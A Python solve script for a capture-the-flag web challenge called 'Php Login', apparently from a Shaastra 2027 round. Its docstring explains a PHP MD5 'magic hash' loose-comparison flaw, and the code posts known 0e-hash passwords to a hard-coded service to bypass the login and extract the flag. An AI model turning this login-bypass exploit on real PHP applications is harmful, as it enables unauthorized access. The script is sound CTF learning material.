#!/usr/bin/env python3
"""Php Login (web) - Shaastra 2027 Round 2.

Observation:
- Page says "ENCRYPTION: MD5 (DEPRECATED)" and HTML comment:
  "<!-- Dev Note: The system hash is currently set to figure it out. Need to update to bcrypt soon. -->"
- POST password[]=1 -> Fatal error: md5(): Argument #1 ($string) must be of type string, array given in /var/www/html/index.php:14
  So server does: md5($_POST['password']) then compares to a stored hash.

Vuln: PHP loose comparison with "magic hash" MD5 values.
If the stored hash is an "0e..." string that is all digits after 0e, PHP treats it as
scientific notation (0). Any password whose MD5 is also 0e<digits-only> compares equal with ==.

Example magic-hash passwords (md5 starts with 0e and rest digits):
  240610708 -> 0e462097431906509019562988736854
  QNKCDZO   -> 0e830400451993494058024219903391

Service: http://34.14.161.157:8084/
"""

import sys
import urllib.request
import urllib.parse

URL = "http://34.14.161.157:8084/"

# known MD5 magic-hash plaintexts
CANDIDATES = ["240610708", "QNKCDZO", "QLTHNDT", "aabg7XSs", "aabC9RqS"]


def try_password(pw):
    data = urllib.parse.urlencode({"password": pw}).encode()
    req = urllib.request.Request(URL, data=data, method="POST")
    with urllib.request.urlopen(req, timeout=10) as r:
        body = r.read().decode(errors="replace")
    return body


def main():
    for pw in CANDIDATES:
        body = try_password(pw)
        if "Shaastra{" in body:
            # extract flag
            import re
            m = re.search(r"Shaastra\{[^}]+\}", body)
            print("password:", pw)
            print("flag:", m.group(0) if m else "(see body)")
            return
        print("tried", pw, "-> no flag")
    print("no flag found; try more magic hashes")


if __name__ == "__main__":
    main()
